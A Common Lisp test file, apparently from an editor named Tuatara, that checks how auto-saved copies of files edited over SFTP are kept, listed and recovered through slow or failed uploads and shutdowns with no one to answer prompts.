  (with-stand-in-sftp (dir log)
    (let* ((file (concatenate 'string (namestring dir) "notes.txt")) (name (concatenate 'string "/ssh:box:" file))
           (kept tuatara-user:*auto-save*))
      (alexandria:write-string-into-file "first" file)
      (sb-int:encapsulate 'tuatara.defaults::send-remote-copy 'slow
                          (lambda (send job) (sleep seconds) (tuatara.runtime:job-check-stop) (funcall send job)))
      (unwind-protect
           (progn (setf tuatara-user:*auto-save* t)
                  (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                  "M->" (typed-keys " more")
                                  (lambda () (funcall function (remote-buffer-of name) file))))
        (sb-int:unencapsulate 'tuatara.defaults::send-remote-copy 'slow)
        (setf tuatara-user:*auto-save* kept)
        (tuatara.runtime:wait-until (lambda ()
                                      (tuatara.runtime:take-in-jobs)
                                      (null (tuatara.defaults::running-jobs)))
                                    10)
        (dolist (buffer tuatara.buffer:*buffers*)
          (when (tuatara.defaults::buffer-remote buffer) (tuatara.defaults::delete-auto-save buffer)))
        (copies-gone-p)
        (kill-remote-buffers)))))

(defun ended-while-a-save-waits (buffer &key (seconds tuatara.defaults::*no-one-to-ask-save-seconds*))
  "End the editor with no one to ask while a save of BUFFER asked for still waits, with
SECONDS for its copies and saves; what its log says."
  (let ((tuatara.defaults::*waiting-save-functions* (list (lambda (other)
                                                            (when (eq other buffer)
                                                              (tuatara.defaults::save-buffer-with-care other)))))
        (tuatara.defaults::*changes-answered-for* nil)
        (tuatara.defaults::*save-wait* 1/20)
        (tuatara.defaults::*no-one-to-ask-save-seconds* seconds))
    (with-functions-replaced ((tuatara.defaults::stop-daemon (constantly nil))
                              (tuatara.defaults::guard-leaving (constantly nil)))
      (with-output-to-string (*error-output*)
        (let ((tuatara.defaults::*daemon* t) (tuatara.defaults::*editor-end* (tuatara.defaults::make-editor-end)))
          (tuatara.defaults::stop-with-no-one-to-ask nil "ended"))))))

(define-test (remote-files a-file-being-sent-is-waited-for-at-the-end)
  ;; ended with no one to ask: the file is on the other machine before the editor goes, and its auto-saved copy goes
  ;; only then
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (call-with-slow-sending
       1 (lambda (buffer file)
           (let ((log (ended-while-a-save-waits buffer)))
             (is string= "first more" (file-text file))
             (false (search "cut short" log) "~a" log)
             (false (tuatara.buffer:buffer-modified-p buffer))
             (is equal nil (auto-saved-text buffer)))))))

(define-test (remote-files a-sending-cut-short-leaves-the-copy)
  ;; what sends the file takes longer than there is: that is said, the text is in the auto-saved copy, and the next
  ;; start counts it among those not sent
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (call-with-slow-sending
       4 (lambda (buffer file)
           (let ((log (ended-while-a-save-waits buffer :seconds 2)))
             (is string= "first" (file-text file))
             (true (search "cut short: notes.txt (not yet sent to its machine)" log) "~a" log)
             ;; written anew as the sending began
             (tuatara.runtime:wait-until (lambda () (equal "first more" (auto-saved-text buffer))) 5)
             (is equal "first more" (auto-saved-text buffer))
             (is eq :unsent (getf (find (tuatara.defaults::buffer-remote-name buffer)
                                        (tuatara.defaults::auto-save-copies)
                                        :key (lambda (copy) (getf copy :file)) :test #'equal)
                                  :state)))))))

(define-test (remote-files a-copy-is-kept-until-the-file-is-there)
  ;; of an ordinary save too: the copy is there while the file is sent, goes once it is there, and stays when the
  ;; sending fails, the buffer then not saved and the editor not left on a yes
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (dolist (fails '(nil t))
        (call-with-slow-sending
         2 (lambda (buffer file)
             (let ((tuatara.defaults::*save-wait* 1/20))
               (tuatara.defaults::save-buffer-with-care buffer)
               (true (tuatara.runtime:wait-until (lambda ()
                                                   (tuatara.runtime:take-in-jobs)
                                                   (and (tuatara.defaults::being-sent-p buffer)
                                                        (equal "first more" (auto-saved-text buffer))))
                                                 3/2 :interval 1/100)
                     "a copy while it is sent")
               (is string= "first" (file-text file))
               (when fails (alexandria:write-string-into-file "by another" file :if-exists :supersede))
               (with-functions-replaced ((tuatara.defaults::y-or-n-p* (constantly t)))
                 (is eq fails (null (tuatara.defaults::jobs-quit-query)) "left once it is there"))
               (copies-gone-p)
               (is eq fails (and (tuatara.buffer:buffer-modified-p buffer) t))
               (is equal (if fails "first more" nil) (auto-saved-text buffer))
               (is string= (if fails "by another" "first more") (file-text file))))))))

(define-test (remote-files nothing-is-asked-over-there-as-the-editor-ends)
  ;; the last save left the file there partly written, which takes a yes to write over: with no one to give it, it
  ;; stays as it is and the text is in the copy; C-g at the question is a no too
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (dolist (ending '(t nil))
        (call-with-slow-sending
         0 (lambda (buffer file)
             (setf (tuatara.defaults::remote-file-partly (tuatara.defaults::buffer-remote buffer)) t)
             (if ending
                 (ended-while-a-save-waits buffer)
                 (with-functions-replaced ((tuatara.defaults::yes-or-no-p*
                                            (lambda (&rest arguments)
                                              (declare (ignore arguments))
                                              (error 'tuatara.runtime:quit))))
                   (tuatara.defaults::save-buffer-with-care buffer)
                   (tuatara.defaults::wait-for-saving tuatara.runtime:*jobs*)))
             (is string= "first" (file-text file))
             (true (tuatara.buffer:buffer-modified-p buffer))
             (when ending (is equal "first more" (auto-saved-text buffer))))))))

(defun ended-inside-question (question)
  "End the editor with no one to ask, as at logout, while QUESTION, keys that ask something,
waits for its answer in the buffer of a file on another machine changed to \"new first\",
a save of it asked for still waiting, which adds an ! as it is made. A list: the text there then, that
of the auto-saved copy, true when the buffer has changes not saved, and what the log says."
  (with-stand-in-sftp (dir log)
    (let* ((file (concatenate 'string (namestring dir) "notes.txt")) (name (concatenate 'string "/ssh:box:" file))
           (buffer nil) (tuatara-user:*auto-save* t)
           (tuatara.defaults::*editor-end* nil) (tuatara.defaults::*changes-answered-for* nil)
           (tuatara.command:*tick-functions* (adjoin 'tuatara.defaults::end-when-asked
                                                     tuatara.command:*tick-functions*))
           (tuatara.defaults::*waiting-save-functions*
             (list (lambda (other) (when (eq other buffer) (tuatara.defaults::save-buffer-with-care other)))))
           (tuatara.defaults::*before-save-functions*
             (cons (lambda (other)
                     (when (eq other buffer)
                       (tuatara.buffer:buffer-insert other (tuatara.buffer:buffer-size other) "!"))
                     nil)
                   tuatara.defaults::*before-save-functions*)))
      (alexandria:write-string-into-file "first" file)
      (unwind-protect
           (with-functions-replaced ((tuatara.defaults::guard-leaving (constantly nil)))
             (let ((said (with-output-to-string (*error-output*)
                           (remote-session (visit-keys name)
                                           (list :until (lambda () (setf buffer (remote-buffer-of name))))
                                           (typed-keys "new ")
                                           question
                                           (lambda ()
                                             (let ((end (tuatara.defaults::make-editor-end)))
                                               (setf (tuatara.defaults::editor-end-asked end) t
                                                     tuatara.defaults::*editor-end* end))
                                             (tuatara.command:wake-editor tuatara.command:*editor*))
                                           '(:wait 1/2)))))
               (list (file-text file) (auto-saved-text buffer) (and (tuatara.buffer:buffer-modified-p buffer) t) said)))
        (when buffer (tuatara.defaults::delete-auto-save buffer))
        (copies-gone-p)
        (kill-remote-buffers)))))

(define-test (remote-files a-question-open-holds-nothing-back-at-the-end)
  ;; the question is given up as the editor ends: what is saved for it is changed, taken in and sent all the same
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (dolist (question '("" "C-x C-f" "C-x k" "M-x"))
        (destructuring-bind (there copy modified log) (ended-inside-question question)
          (is string= "new first!" there "~s open" question)
          (is equal nil copy "~s open" question)
          (false modified "~s open" question)
          (false (search "cut short" log) "~s open: ~a" question log)))))

(define-test (remote-files a-save-held-back-has-not-ended)
  ;; what follows a save held back for a question has not begun: it does not count as over, and is named as running
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (call-with-slow-sending
       0 (lambda (buffer file)
           (let ((tuatara.command::*buffers-held-by-questions* (list (list buffer)))
                 (tuatara.command::*taking-in-inside-question* t)
                 (tuatara.defaults::*save-wait* 1/20))
             (tuatara.defaults::save-buffer-with-care buffer)
             (false (tuatara.defaults::wait-for-saving tuatara.runtime:*jobs* :seconds 5))
             (is string= "first" (file-text file))
             (true (search "notes.txt" (or (tuatara.defaults::saves-running-words) "")) "named"))
           (true (tuatara.defaults::wait-for-saving tuatara.runtime:*jobs* :seconds 10))
           (is string= "first more" (file-text file))))))

(define-test (remote-files a-sending-that-never-began-is-said)
  ;; a function called after a save that asks something is given up as the editor ends, and the sending with it
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (call-with-slow-sending
       0 (lambda (buffer file)
           (let* ((tuatara.defaults::*after-save-functions*
                    (cons (lambda (saved) (declare (ignore saved)) (tuatara.defaults::y-or-n-p* "Sure?"))
                          tuatara.defaults::*after-save-functions*))
                  (log (ended-while-a-save-waits buffer)))
             (is string= "first" (file-text file))
             (is equal "first more" (auto-saved-text buffer))
             (true (or (search "notes.txt saved here but not sent to its machine" log)
                       (search "notes.txt not saved as asked" log))
                   "~a" log))))))

(define-test (remote-files changes-not-sent-are-offered-when-visited-again)
  ;; the auto-saved copy goes by the file's name there: told of as the file is visited again and at the start, never
  ;; as older or gone, and taken back by recover-file or from the list; a safe visit says nothing of it. One of a
  ;; file here that is gone is listed so
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "again.txt")) (name (concatenate 'string "/ssh:box:" file))
               (tuatara-user:*auto-save* t)
               (tuatara-user:*auto-save-directory* (concatenate 'string (namestring dir) "copies/"))
               (shown (list :until (lambda () (remote-buffer-of name))))
               (told (list :until (lambda () (search "again.txt has changes auto-saved" (messages-since-step)))))
               (asked (list :until (lambda ()
                                     (tuatara.frontend.fake:fake-frame-showing
                                      (tuatara.command:editor-frontend tuatara.command:*editor*)
                                      "Recover again.txt")))))
          (flet ((text () (tuatara.buffer:buffer-string (remote-buffer-of name)))
                 (states (of) (loop for copy in (tuatara.defaults::auto-save-copies)
                                    when (equal of (getf copy :file)) collect (getf copy :state))))
            (alexandria:write-string-into-file "first" file)
            (unwind-protect
                 (progn
                   (with-functions-replaced ((tuatara.defaults::remote-upload
                                              (lambda (&rest arguments) (declare (ignore arguments)) (error "lost"))))
                     (remote-session (visit-keys name) shown "M->" (typed-keys " more")
                                     (lambda ()
                                       (tuatara.defaults::save-buffer-with-care (remote-buffer-of name))
                                       (tuatara.defaults::wait-for-saving tuatara.runtime:*jobs*)
                                       (true (wait-until
                                              (lambda ()
                                                (tuatara.runtime:take-in-jobs)
                                                (equal "first more" (auto-saved-text (remote-buffer-of name))))
                                              10)))))
                   (kill-remote-buffers)
                   (is equal '(:unsent) (states name))
                   (is = 1 (count-if #'tuatara.defaults::copy-to-take-p (tuatara.defaults::auto-save-copies)))
                   (remote-session (visit-keys name) told
                                   (lambda () (is string= "first" (text)))
                                   "M-x r e c o v e r - f i l e RET" asked "y"
                                   (list :until (lambda () (string= "first more" (text)))))
                   ;; the one taken in, not saved, and that of the buffer, made as the session ended
                   (is equal '(:unsent :unsent) (states name))
                   (tuatara.buffer:buffer-mark-saved (remote-buffer-of name))
                   (kill-remote-buffers)
                   (copies-gone-p)
                   ;; made again, and taken back from the list
                   (tuatara.defaults::write-auto-save (tuatara.text:string->rope "from the list") name
                                                      (tuatara.defaults::auto-save-path name))
                   (let ((tuatara.defaults::*save-wait* 0)) ; still being read as the command ends
                     (remote-session (lambda ()
                                       (tuatara.defaults::visit-entry
                                        (make-instance 'tuatara.defaults::auto-saves-mode) nil (list :file name) nil))
                                     shown asked "y"
                                     (list :until (lambda () (string= "from the list" (text))))))
                   (tuatara.buffer:buffer-mark-saved (remote-buffer-of name))
                   (kill-remote-buffers)
                   (copies-gone-p)
                   (tuatara.defaults::write-auto-save (tuatara.text:string->rope "again") name
                                                      (tuatara.defaults::auto-save-path name))
                   (let ((start (messages-mark)))
                     (remote-session (format nil "C-u ~a" (visit-keys name)) shown '(:wait 1/2))
                     (true (tuatara.io:safe-visit-p (remote-buffer-of name)))
                     (false (search "again.txt has changes" (messages-since start))))
                   (let ((old (concatenate 'string (namestring dir) "remote/x/again.txt")))
                     (tuatara.defaults::write-auto-save (tuatara.text:string->rope "old") old
                                                        (tuatara.defaults::auto-save-path old))
                     (is equal '(:gone) (states old))))
              (kill-remote-buffers)))))))

(defmacro with-copy-not-sent ((file name) &body body)
  "Run BODY with FILE, \"first\", on another machine, visited as NAME, and a copy of changes to
it, \"found\", that no buffer here wrote; TEXT, SHOWN and ASKED there the text of its buffer and
the steps waiting until it is shown and until \\[recover-file] asks; its buffers killed after."
  `(if (null (sftp-server-program))
       (skip "no sftp-server here" (true nil))
       (with-stand-in-sftp (dir log)
         (let* ((,file (concatenate 'string (namestring dir) "found.txt"))
                (,name (concatenate 'string "/ssh:box:" ,file))
                (tuatara-user:*auto-save* t)
                (tuatara-user:*auto-save-directory* (concatenate 'string (namestring dir) "copies/"))
                (shown (list :until (lambda () (remote-buffer-of ,name)))))
           (flet ((text () (tuatara.buffer:buffer-string (remote-buffer-of ,name)))
                  (asked (words) (list :until (lambda ()
                                                (tuatara.frontend.fake:fake-frame-showing
                                                 (tuatara.command:editor-frontend tuatara.command:*editor*) words)))))
             (declare (ignorable #'text #'asked))
             (alexandria:write-string-into-file "first" ,file)
             (sb-posix:utimes ,file 1000 1000)
             (tuatara.io:ensure-private-directory (tuatara.defaults::auto-save-directory))
             (tuatara.defaults::write-auto-save (tuatara.text:string->rope "found") ,name
                                                (tuatara.defaults::auto-save-path ,name))
             ;; made to the file as it is there now
             (tuatara.defaults::write-copy-note (tuatara.defaults::auto-save-path ,name) '(5 1000))
             (unwind-protect (progn ,@body)
               (kill-remote-buffers)))))))

(defun session-messages (&rest steps)
  "What *Messages* says while REMOTE-SESSION runs STEPS."
  (let ((start (messages-mark)))
    (apply #'remote-session steps)
    (messages-since start)))

(define-test (remote-files a-copy-declined-stays-until-later-text-is-sent)
  ;; visited and killed, a safe visit too, the copy is there and told of again; once a later text was sent it stays,
  ;; told of no more, listed as older; written again by the Tuatara it is of, it counts again
  (with-copy-not-sent (file name)
    (let ((told (list :until (lambda () (search "found.txt has changes auto-saved" (messages-since-step))))))
      (dotimes (i 2)
        (remote-session (visit-keys name) told)
        (kill-remote-buffers)
        (copies-gone-p)
        (is equal '(("found" :unsent)) (copy-states)))
      (remote-session (format nil "C-u ~a" (visit-keys name)) shown)
      (kill-remote-buffers)
      (copies-gone-p)
      (is equal '(("found" :unsent)) (copy-states))
      (remote-session (visit-keys name) told "M->" (typed-keys " more")
                      (lambda () (is = 1 (tuatara.defaults::auto-save-every-change)))
                      (lambda () (is equal '(("first more" :unsent) ("found" :unsent)) (copy-states)))
                      "C-x C-s"
                      (list :until (lambda () (and (string= "first more" (file-text file))
                                                   (equal '(("found" :older)) (copy-states))))))
      (kill-remote-buffers)
      (copies-gone-p)
      (is equal '(("found" :older)) (copy-states))
      (false (search "found.txt has changes" (session-messages (visit-keys name) shown '(:wait 1/2))))
      (kill-remote-buffers)
      (tuatara.defaults::write-auto-save (tuatara.text:string->rope "found, and more") name
                                         (tuatara.defaults::auto-save-path name))
      (is equal '(("found, and more" :unsent)) (copy-states)))))

(define-test (remote-files a-text-saved-here-alone-keeps-its-copy)
  ;; saved to the copy in the cache, what sends it broken off before it began: killed, its auto-saved copy stays
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (call-with-slow-sending
       0 (lambda (buffer file)
           (let ((copy (tuatara.defaults::auto-save-path (tuatara.defaults::buffer-remote-name buffer))))
             (tuatara.defaults::auto-save-every-change)
             (tuatara.buffer:buffer-mark-saved buffer)
             (tuatara.buffer:kill-buffer buffer)
             (copies-gone-p)
             (is string= "first" (file-text file))
             (is string= "first more" (file-text copy))
             (tuatara.defaults::delete-auto-save-copies (list copy))
             (copies-gone-p))))))

(define-test (remote-files a-file-changed-there-after-its-copy-is-not-written-over-unasked)
  ;; the file there changed after the copy was made, the clock there behind, ahead, or its time the same with another
  ;; size; or how it was is not known: said at the visit and beside the question, and asked about as the text recovered
  ;; is saved, once; the copy goes when it is sent
  (loop for (text time note since) in '(("others" 500 (5 1000) "has changed since")
                                        ("other" 4000000000 (5 1000) "has changed since")
                                        ("others" 1000 (5 1000) "has changed since")
                                        ("first" 1000 nil "may have changed since"))
        do (with-copy-not-sent (file name)
             (alexandria:write-string-into-file text file :if-exists :supersede)
             (sb-posix:utimes file time time)
             (tuatara.defaults::write-copy-note (tuatara.defaults::auto-save-path name) note)
             (true (search (format nil "not sent; the file there ~a" since)
                           (session-messages (visit-keys name) shown '(:wait 1/2)
                                             "M-x r e c o v e r - f i l e RET" (asked since) "y"
                                             (list :until (lambda () (string= "found" (text))))
                                             "C-x C-s" (asked "Overwrite found.txt with this buffer?")
                                             "n o RET" (asked "found.txt is not saved: its file")))
                   "~a" since)
             (is string= text (file-text file))
             ;; the buffer's own copy, made of the changes taken in, says as little of the file as the one taken
             (let ((own (tuatara.defaults::own-copy (remote-buffer-of name))))
               (true own)
               (is equal note (values (tuatara.defaults::read-copy-note
                                       (tuatara.defaults::written-copy-path own)
                                       (tuatara.defaults::written-copy-stamp own)))))
             (remote-session (lambda () (tuatara.defaults::show-buffer (remote-buffer-of name)))
                             "C-x C-s" (asked "Overwrite found.txt with this buffer?") "y e s RET"
                             (list :until (lambda () (string= "found" (file-text file))))
                             (list :until (lambda () (null (copy-states))))))))

(define-test (remote-files a-file-as-it-was-there-is-saved-over-unasked)
  ;; the file there is as it was when the copy was made, though its time is ahead of the clock here: neither said to
  ;; have changed nor asked about; what a buffer notes with its own copy is how the file is there
  (with-copy-not-sent (file name)
    (sb-posix:utimes file 4000000000 4000000000)
    (tuatara.defaults::write-copy-note (tuatara.defaults::auto-save-path name) '(5 4000000000))
    (false (search "changed since: "
                   (session-messages (visit-keys name) shown '(:wait 1/2)
                                     "M-x r e c o v e r - f i l e RET" (asked "has not changed since") "y"
                                     (list :until (lambda () (string= "found" (text))))
                                     (lambda ()
                                       (tuatara.defaults::auto-save-every-change)
                                       (is equal '(5 4000000000)
                                           (values (tuatara.defaults::read-copy-note
                                                    (concatenate 'string (tuatara.defaults::auto-save-path name) "~2")
                                                    (tuatara.io:path-stamp file)))))
                                     "C-x C-s" (list :until (lambda () (string= "found" (file-text file)))))))
    (true (wait-until (lambda () (null (uiop:directory-files tuatara-user:*auto-save-directory*))) 10)
          "nothing left beside the copies either")))

(define-test (remote-files a-copy-written-while-a-text-is-sent-is-still-offered)
  ;; a second Tuatara auto-saves its text after this one saved and before that is there: not passed over by it
  (with-copy-not-sent (file name)
    (let ((late (tuatara.defaults::numbered-copy (tuatara.defaults::auto-save-path name) 5)))
      (sb-int:encapsulate 'tuatara.defaults::send-remote-copy 'other
                          (lambda (send job)
                            (sleep 1/20)
                            (tuatara.defaults::write-auto-save (tuatara.text:string->rope "late") name late)
                            (funcall send job)))
      (unwind-protect
           (remote-session (visit-keys name) shown "M->" (typed-keys " more") "C-x C-s"
                           (list :until (lambda ()
                                          (and (string= "first more" (file-text file))
                                               (equal '(("found" :older) ("late" :unsent)) (copy-states))))))
        (sb-int:unencapsulate 'tuatara.defaults::send-remote-copy 'other))
      (is equal '(("found" :older) ("late" :unsent)) (copy-states)))))

(define-test (remote-files a-copy-taken-in-goes-though-the-buffer-is-killed-while-it-is-sent)
  ;; its changes are in the text on its way: once that is there the copy goes
  (with-copy-not-sent (file name)
    (sb-int:encapsulate 'tuatara.defaults::send-remote-copy 'slow
                        (lambda (send job) (sleep 1/2) (funcall send job)))
    (unwind-protect
         (let ((tuatara.defaults::*save-wait* 1/20))
           (remote-session (visit-keys name) shown "M-x r e c o v e r - f i l e RET" (asked "Auto-saved") "y"
                           (list :until (lambda () (string= "found" (text))))
                           (lambda ()
                             (let ((buffer (remote-buffer-of name)))
                               (tuatara.defaults::save-buffer-with-care buffer)
                               (true (tuatara.runtime:wait-until
                                      (lambda ()
                                        (tuatara.runtime:take-in-jobs)
                                        (tuatara.defaults::being-sent-p buffer))
                                      5 :interval 1/100))
                               (tuatara.defaults::auto-save-killed buffer)
                               (tuatara.buffer:kill-buffer buffer)))
                           (list :until (lambda ()
                                          (and (string= "found" (file-text file)) (null (copy-states)))))))
      (sb-int:unencapsulate 'tuatara.defaults::send-remote-copy 'slow))
    (is string= "found" (file-text file))
    (is equal '() (copy-states))))

(define-test (remote-files writing-over-a-file-changed-there-is-asked-once)
  ;; agreed to, a later save of the same text, as after a sending that failed, does not ask again; not agreed, it does
  (with-copy-not-sent (file name)
    (tuatara.defaults::write-copy-note (tuatara.defaults::auto-save-path name) '(4 1000))
    (remote-session (visit-keys name) shown "M-x r e c o v e r - f i l e RET" (asked "has changed since") "y"
                    (list :until (lambda () (string= "found" (text)))))
    (let ((buffer (remote-buffer-of name)) (asked 0) (answer nil))
      (with-functions-replaced ((tuatara.defaults::yes-or-no-p*
                                 (lambda (&rest question) (declare (ignore question)) (incf asked) answer)))
        (flet ((agreed () (and (tuatara.defaults::recovered-over-agreed-p buffer nil) t)))
          (is equal '(nil nil) (list (agreed) (agreed)))
          (is = 2 asked)
          (setf answer t)
          (is equal '(t t) (list (agreed) (agreed)))
          (is = 3 asked))))))

(define-test (remote-files what-is-not-known-of-the-file-there-is-asked-about)
  ;; no note, one cut short or that makes no sense, or a server that gives no time: not known whether the file changed,
  ;; never taken for unchanged; a sending under way as the copy was made: changed, by whom is not known
  (with-copy-not-sent (file name)
    (remote-session (visit-keys name) shown)
    (let* ((buffer (remote-buffer-of name)) (remote (tuatara.defaults::buffer-remote buffer))
           (copy (tuatara.defaults::auto-save-path name)) (stamp (tuatara.io:path-stamp copy)))
      (flet ((noted (text)
               (if text
                   (put-file (tuatara.defaults::copy-note-path copy) text)
                   (delete-file (tuatara.defaults::copy-note-path copy)))
               (tuatara.defaults::changed-there buffer (values (tuatara.defaults::read-copy-note copy stamp)))))
        (is eq nil (noted (format nil "there 5 1000~%")))
        (is eq nil (noted (format nil "there 5 1000 sending~%passed 1 1~%")))
        (is eq :changed (noted (format nil "there 6 1000~%")))
        (is eq :sending (noted (format nil "there 6 1000 sending~%")))
        (dolist (text (list "" "there 5 1000" (format nil "there 5x 1000y~%") (format nil "there 5~%")
                            (format nil "there 5 1000 7~%") (format nil "there 5 1000 sen~%")
                            (format nil "passed 5 1000~%") nil))
          (is eq :unknown (noted text) "~s" text))
        ;; what is written is what is read
        (dolist (there '((5 1000) (-1 -1) (5 1000 :sending) nil))
          (tuatara.defaults::write-copy-note copy there stamp)
          (is equal (list there t) (multiple-value-list (tuatara.defaults::read-copy-note copy stamp))))
        (true (search "not known" (tuatara.defaults::recover-details buffer 0 1 '(6 1000 :sending) 0)))
        (dolist (attributes '((:size 5) (:size 5 :mtime 0) (:mtime 1000)))
          (setf (tuatara.defaults::remote-file-attributes remote) attributes)
          (is eq :unknown (noted (format nil "there 5 1000~%")) "~s" attributes)
          (is eq nil (tuatara.defaults::there-to-note buffer) "~s" attributes))
        ;; and it is asked about before the text taken in is saved
        (dolist (there '(nil (6 1000 :sending)))
          (let ((asked 0))
            (tuatara.defaults::note-copy-taken buffer copy stamp there)
            (with-functions-replaced ((tuatara.defaults::yes-or-no-p*
                                       (lambda (&rest question) (declare (ignore question)) (incf asked) nil)))
              (false (tuatara.defaults::recovered-over-agreed-p buffer nil))
              (is = 1 asked))))))))

(define-test (remote-files a-note-tells-a-sending-from-here)
  ;; what is typed while a text is sent is copied with a word of that; once the text is there the note is made anew,
  ;; the copy not written again, so that after a crash the change there is not taken for another's
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (call-with-slow-sending
       1 (lambda (buffer file)
           (let ((tuatara.defaults::*save-wait* 1/20))
             (flet ((note ()
                      (let ((own (tuatara.defaults::own-copy buffer)))
                        (and own (values (tuatara.defaults::read-copy-note
                                          (tuatara.defaults::written-copy-path own)
                                          (tuatara.defaults::written-copy-stamp own)))))))
               (tuatara.defaults::save-buffer-with-care buffer)
               (true (tuatara.runtime:wait-until (lambda ()
                                                   (tuatara.runtime:take-in-jobs)
                                                   (tuatara.defaults::being-sent-p buffer))
                                                 5 :interval 1/100))
               (tuatara.buffer:buffer-insert buffer 0 "typed ")
               (is = 1 (tuatara.defaults::auto-save-every-change))
               (is equal '(:sending) (cddr (note)))
               (let ((stamp (tuatara.defaults::written-copy-stamp (tuatara.defaults::own-copy buffer))))
                 (true (tuatara.runtime:wait-until
                        (lambda ()
                          (tuatara.runtime:take-in-jobs)
                          (and (string= "first more" (file-text file)) (null (cddr (note)))))
                        10 :interval 1/50))
                 (is equal (list 10 (- (file-write-date file) tuatara.dates:+unix-epoch+)) (note))
                 (true (tuatara.io:same-content-p
                        stamp (tuatara.io:path-stamp (tuatara.defaults::written-copy-path
                                                      (tuatara.defaults::own-copy buffer))))))))))))

(define-test (remote-files a-place-taken-has-no-word-of-the-copy-before)
  ;; the note beside a copy that made way, or was deleted, is not taken for the new one's when its own cannot be written
  (with-copy-not-sent (file name)
    (remote-session (visit-keys name) shown)
    (let ((buffer (remote-buffer-of name))
          (place (tuatara.defaults::numbered-copy (tuatara.defaults::auto-save-path name) 2)))
      (tuatara.defaults::write-copy-note place '(5 1000))
      (tuatara.buffer:buffer-insert buffer 0 "x")
      (with-functions-replaced ((tuatara.defaults::write-copy-note
                                 (lambda (&rest all) (declare (ignore all)) (error "full"))))
        (tuatara.defaults::auto-save-every-change))
      (is string= "xfirst" (file-text place))
      (is eq nil (values (tuatara.defaults::read-copy-note place (tuatara.io:path-stamp place))))
      (tuatara.buffer:buffer-mark-saved buffer))))

(define-test (remote-files a-copy-named-after-the-cache-is-told-as-one)
  ;; the copy of a file on another machine as Tuatara 0.90.78 named it, by the place in the cache: listed by the
  ;; file's name there while the cache knows it, RET recovering it into that file; else as one of a machine not
  ;; known, RET showing its text safely, and nothing written to the cache
  (with-copy-not-sent (file name)
    (let ((place nil) (mode (make-instance 'tuatara.defaults::auto-saves-mode)))
      (tuatara.defaults::delete-auto-save-copies (list (tuatara.defaults::auto-save-path name)))
      (copies-gone-p)
      (remote-session (visit-keys name) shown)
      (setf place (tuatara.io:native (tuatara.buffer:buffer-file (remote-buffer-of name))))
      (kill-remote-buffers)
      (flet ((listed ()
               (tuatara.defaults::write-auto-save (tuatara.text:string->rope "of before") place
                                                  (tuatara.defaults::auto-save-path place))
               (first (tuatara.defaults::auto-save-copies))))
        (let ((copy (listed)))
          (is equal (list name :earlier) (list (getf copy :file) (getf copy :state)))
          (remote-session (lambda () (tuatara.defaults::visit-entry mode nil copy nil))
                          shown (asked "Recover found.txt") "y"
                          (list :until (lambda () (string= "of before" (text))))
                          ;; nothing was noted with it of the file there
                          "C-x C-s" (asked "Overwrite found.txt with this buffer?") "y e s RET"
                          (list :until (lambda () (string= "of before" (file-text file))))
                          (list :until (lambda () (null (copy-states))))))
        (kill-remote-buffers)
        (with-functions-replaced ((tuatara.defaults::cache-entry-of (constantly nil)))
          (let ((copy (listed)) (before (file-text place)))
            (is eq :earlier (getf copy :state))
            (is string= "found.txt, on a machine not known any more" (tuatara.defaults::copy-file-words copy))
            (remote-session (lambda () (tuatara.defaults::visit-entry mode nil copy nil))
                            (asked "on a machine not known any more")
                            (lambda ()
                              (let ((buffer (tuatara.command:current-buffer)))
                                (is string= "of before" (tuatara.buffer:buffer-string buffer))
                                (true (tuatara.io:safe-visit-p buffer))
                                (tuatara.buffer:kill-buffer buffer))))
            (is string= before (file-text place))
            (is equal '(("of before" :earlier)) (copy-states))))))))

(define-test (remote-files the-copy-of-a-text-on-its-way-is-in-use)
  ;; the buffer shows as saved while its text is sent, and the copy is not among those to forget
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (call-with-slow-sending
       2 (lambda (buffer file)
           (declare (ignore file))
           (let ((tuatara.defaults::*save-wait* 1/20))
             (tuatara.defaults::save-buffer-with-care buffer)
             (true (tuatara.runtime:wait-until (lambda ()
                                                 (tuatara.runtime:take-in-jobs)
                                                 (and (tuatara.defaults::being-sent-p buffer)
                                                      (equal "first more" (auto-saved-text buffer))))
                                               3/2 :interval 1/100))
             (false (tuatara.buffer:buffer-modified-p buffer))
             (let ((copy (tuatara.defaults::auto-save-path (tuatara.defaults::buffer-remote-name buffer))))
               (true (member copy (tuatara.defaults::auto-saves-in-use) :test #'string=))
               (false (tuatara.defaults::delete-copy-not-in-use copy))
               (true (probe-file copy))))))))

(define-test (remote-files a-copy-is-known-though-the-cache-is-reached-through-a-link)
  ;; the copies of files on other machines are told by both names of the cache directory; nothing beside them, nor
  ;; what a link in their place leads to, is one
  (with-test-directory (dir)
    (let* ((at (lambda (name) (concatenate 'string (namestring dir) name)))
           (tuatara-user:*cache-directory* (funcall at "linked/")))
      (ensure-directories-exist (funcall at "real/"))
      (ensure-directories-exist (funcall at "elsewhere/"))
      (sb-posix:symlink (funcall at "real") (funcall at "linked"))
      ;; by the name it is given, a copy is told before anything has asked where the copies are
      (true (tuatara.defaults::remote-copy-p (funcall at "linked/remote/a/b.txt")))
      (unwind-protect
           (progn
             (is string= (funcall at "linked/remote/") (tuatara.defaults::private-cache-directory "remote/"))
             (loop for (name copy) in '(("linked/remote/a/b.txt" t) ("real/remote/a/b.txt" t) ("real/b.txt" nil)
                                        ("real/remote-x/b.txt" nil) ("linked/latex/b.txt" nil)
                                        ("elsewhere/b.txt" nil))
                   do (is eq copy (and (tuatara.defaults::remote-copy-p (funcall at name)) t) name))
             (sb-posix:rmdir (funcall at "real/remote"))
             (sb-posix:symlink (funcall at "elsewhere") (funcall at "real/remote"))
             (ignore-errors (tuatara.defaults::private-cache-directory "remote/"))
             (false (tuatara.defaults::remote-copy-p (funcall at "elsewhere/b.txt"))))
        (remhash (tuatara.defaults::cache-directory-start) tuatara.defaults::*cache-real-starts*)))))

